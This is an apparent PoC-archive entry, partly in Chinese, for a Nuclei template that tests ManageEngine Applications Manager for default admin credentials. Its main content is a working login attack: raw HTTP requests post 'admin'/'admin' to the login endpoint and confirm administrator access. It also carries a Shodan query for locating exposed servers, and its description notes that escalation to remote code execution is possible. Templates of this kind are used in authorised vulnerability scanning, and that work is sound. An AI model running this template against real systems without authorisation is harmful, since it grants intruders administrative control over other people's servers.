---
title: 'app-manager-default-login: ManageEngine Applications Manager - Default Credentials'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ManageEngine Applications Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zoho/app-manager-default-login.yaml
biupoc_url: https://poc.biu.life/ti/m_UdKDPQ7gzS1xqoh0uIYBFs_TltKKORb7JdRsbBF6uruwUgQAeic35yTHPWOZ4cgu6lCek33ZwCjvR99L9a7aF-wuaikpRc_0u2gYJej7UCLsuP3Y0I0R6Sz4Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/zoho/app-manager-default-login.yaml
- https://www.tenable.com/plugins/nessus/63158
- https://www.manageengine.com/products/applications_manager/help/getting-started-applications-manager.html
- https://github.com/projectdiscovery/nuclei-templates/issues/12959
- https://pitstop.manageengine.com/portal/en/community/topic/change-default-password-application-manager-opmanager-plugin
- https://www.ittsystems.com/manageengine-applications-manager-beginners-guide/
- https://pentest-tools.com/vulnerabilities-exploits/manageengine-applications-manager-default-credentials_26602
- https://www.manageengine.com/products/applications_manager/howtodemos/getting-started/login.html
- https://pitstop.manageengine.com/portal/en/kb/articles/how-to-reset-applications-manager-login-password-for-admin-account
---

# app-manager-default-login: ManageEngine Applications Manager - Default Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m_UdKDPQ7gzS1xqoh0uIYBFs_TltKKORb7JdRsbBF6uruwUgQAeic35yTHPWOZ4cgu6lCek33ZwCjvR99L9a7aF-wuaikpRc_0u2gYJej7UCLsuP3Y0I0R6Sz4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ManageEngine Applications Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default credentials grants administrative access to ManageEngine Applications Manager, which can be later escalated into a RCE via DB queries.

## PoC

```yaml
id: app-manager-default-login

info:
  name: ManageEngine Applications Manager - Default Credentials
  author: 0midC13
  severity: high
  description: |
    Default credentials grants administrative access to ManageEngine Applications Manager, which can be later escalated into a RCE via DB queries.
  reference:
    - https://www.manageengine.com/products/applications_manager/
  metadata:
    shodan-query: title:"Applications Manager Login Screen"
    verified: true
    max-request: 3
  tags: default-login,manageengine,zoho,vuln

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        GET /index.do HTTP/1.1
        Host: {{Hostname}}

  - raw:
      - |
        POST /j_security_check HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}/index.do

        clienttype=html&webstart=&j_username=admin&ScreenWidth=1280&ScreenHeight=709&username={{username}}&j_password={{password}}

  - raw:
      - |
        GET /showresource.do?group=All&method=showResourceTypes&monitor_viewtype=categoryview HTTP/1.1
        Host: {{Hostname}}
        Referer: {{RootURL}}/j_security_check

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "Super Administrator"
          - "Add Application"
        condition: and

      - type: word
        part: body
        words:
          - "j_username"
          - "j_password"
          - "clienttype=html"
        condition: or
        negative: true
# digest: 4b0a00483046022100aae678531e4d89bf0f59789e2e6cd8e2b65bba7979fec88a5c0fc5162ba05fe3022100a87a37ff4ad76dae2f87c566cf110c59d747b90dfb15ecb8c792f2b1e1e23ec7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_app-manager-default-login-manageengine-applications-manager-default-credentials.yaml`](../../pocs/2025/2025_app-manager-default-login-manageengine-applications-manager-default-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zoho/app-manager-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/zoho/app-manager-default-login.yaml
- https://www.tenable.com/plugins/nessus/63158
- https://www.manageengine.com/products/applications_manager/help/getting-started-applications-manager.html
- https://github.com/projectdiscovery/nuclei-templates/issues/12959
- https://pitstop.manageengine.com/portal/en/community/topic/change-default-password-application-manager-opmanager-plugin
- https://www.ittsystems.com/manageengine-applications-manager-beginners-guide/
- https://pentest-tools.com/vulnerabilities-exploits/manageengine-applications-manager-default-credentials_26602
- https://www.manageengine.com/products/applications_manager/howtodemos/getting-started/login.html
- https://pitstop.manageengine.com/portal/en/kb/articles/how-to-reset-applications-manager-login-password-for-admin-account
